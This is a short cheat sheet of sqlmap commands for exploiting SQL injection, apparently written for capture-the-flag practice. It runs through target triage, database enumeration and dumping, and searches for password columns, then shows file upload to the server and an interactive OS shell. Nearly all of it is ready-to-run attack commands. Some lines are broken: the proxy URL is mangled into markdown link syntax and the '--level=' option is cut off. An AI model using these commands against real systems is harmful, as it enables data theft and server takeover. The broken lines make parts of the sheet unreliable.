# SQLMap Cheat Sheet

## 1. Fast Triage & Request Files
Use a saved HTTP request (from Burp/Caido/curl) whenever cookies, custom headers, JSON bodies, or auth tokens are involved.

```bash
# Baseline check (non-interactive)
sqlmap -u "http://TARGET/item?id=1" --batch --banner

# From a saved request file (mark exact injection point with * if needed)
sqlmap -r req.txt --batch --dbs

# Target a single parameter and speed up requests
sqlmap -r req.txt -p id --batch --threads=5 --dbs

# Auth + custom header + proxy (inspect payloads in Burp)
sqlmap -r req.txt --cookie="session=..." --headers="X-API-Key: ..." --proxy="[http://127.0.0.1:8080](http://127.0.0.1:8080)" --batch
```

## 2. Enumeration & Dumping
Walk down the hierarchy instead of dumping everything at once.

```bash
# Current user, DB, hostname, privileges
sqlmap -r req.txt --batch --current-user --current-db --hostname --is-dba

# List databases
sqlmap -r req.txt --batch --dbs

# List tables in a database
sqlmap -r req.txt --batch -D ctf_db --tables

# List columns in a table
sqlmap -r req.txt --batch -D ctf_db -T flags --columns

# Dump specific columns or whole table
sqlmap -r req.txt --batch -D ctf_db -T flags -C id,flag --dump

# Search for flag-like column/table names
sqlmap -r req.txt --batch --search -C flag,secret,password
```

## 3. Techniques, Levels & Risk
Default `level=1, risk=1` only tests GET/POST params with basic payloads.

```bash
# Force specific techniques: B(oolean), E(rror), U(nion), S(tacked), T(ime), Q(uery)
sqlmap -r req.txt --batch --technique=BU --dbs

# Test headers/cookies/User-Agent and OR-based payloads (slower, noisier)
sqlmap -r req.txt --batch --level=
```

File Upload
```
sqlmap -u "link" --data="parameter=value" --cookie="PHPSESSID=id" -p parameter --batch --file-write="script" --file-dest="dest"
```
OS Shell
```
sqlmap -u "link" --data="button" --cookie="PHPSESSID=id" -p search --batch --os-shell
```
